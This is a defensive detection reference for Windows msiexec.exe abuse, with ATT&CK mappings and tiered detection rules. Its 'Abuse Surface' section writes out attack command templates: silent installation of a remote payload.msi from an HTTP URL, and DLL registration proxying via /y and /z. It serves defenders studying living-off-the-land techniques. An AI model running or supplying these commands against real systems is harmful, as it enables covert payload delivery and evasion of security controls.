# msiexec.exe

**Binary:** `C:\Windows\System32\msiexec.exe`
**BSM prefix:** MSI
**ATT&CK:** T1218.007, T1105

## Intended Purpose

Msiexec is the Windows Installer service executable. It installs, modifies, and removes software distributed as MSI packages. Msiexec runs in two modes: as a service (`msiexec /V` or launched by services.exe) and as a client process invoked directly by users or scripts. During installation, msiexec routinely writes executable files (the installed software), modifies registry entries, and spawns child processes (custom actions embedded in the MSI package).

The legitimate behavioral footprint of msiexec is exceptionally broad — it is designed to write executables, modify the registry, and run arbitrary custom actions. Detection therefore focuses on invocation patterns that deviate from standard package installation.

*Reference: [Microsoft Docs — msiexec](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/msiexec)*

## Abuse Surface

1. **Remote MSI installation** — `msiexec /i http://{URL}/payload.msi /q`. Downloads and installs an MSI package from a remote URL. T1218.007, T1105.

2. **DLL registration proxy** — `msiexec /y {DLL}` or `msiexec /z {DLL}`. Registers a DLL via msiexec, bypassing direct regsvr32 invocation. T1218.007.

*Reference: [LOLBAS — Msiexec](https://lolbas-project.github.io/lolbas/Binaries/Msiexec/), [ATT&CK T1218.007](https://attack.mitre.org/techniques/T1218/007/)*

## Behavioral Contrast

Legitimate msiexec installations reference local or network-share MSI files. Remote HTTP-based MSI installation is the primary abuse divergence. DLL registration proxy via `/y` or `/z` is a secondary abuse path that bypasses standard regsvr32 workflows.

## BSM Detections

### BN — Benign

**MSI-BN1** — MSI service or worker process. The msiexec instance is the background service (parent is services.exe or another msiexec service instance). Service-mode msiexec is not directly attacker-controlled.

**MSI-BN2** — Standard MSI operation. Client-mode msiexec with no remote URL, no DLL registration proxy flags, and no anomalous convergence. Normal package installation.

### SUS — Suspicious

**MSI-SUS1** — DLL registration proxy flags (`CmdHasDllRegProxy`). The command line contains `/y` or `/z`, indicating DLL registration through msiexec rather than regsvr32. Rarely used in legitimate workflows.

**MSI-SUS2** — Executable file output (`HasExecutableOutput`). Msiexec wrote a file with an executable extension. This is expected during software installation, so alone it is only SUS.

### OOB — OutOfBound

**MSI-OOB1** — Remote URL in command line (`CmdHasRemoteUrl`). The msiexec command line contains `http://` or `https://`. The MSI package is being downloaded from a remote server rather than installed from a local path or network share. This is the remote-MSI payload delivery technique. Enterprise software deployment uses SCCM, Intune, or GPO-based MSI distribution — not direct HTTP downloads via msiexec.

### CAC — ConfirmedAttackChain

**MSI-CAC1** — Executable output AND LOLBin child (`HasExecutableOutput` AND `HasLolbinChild`). The MSI installation produced executable files and spawned a monitored LOLBin as a child process. The combination of payload staging (executable output) with chain propagation (LOLBin child) from a single MSI confirms a weaponized MSI package.
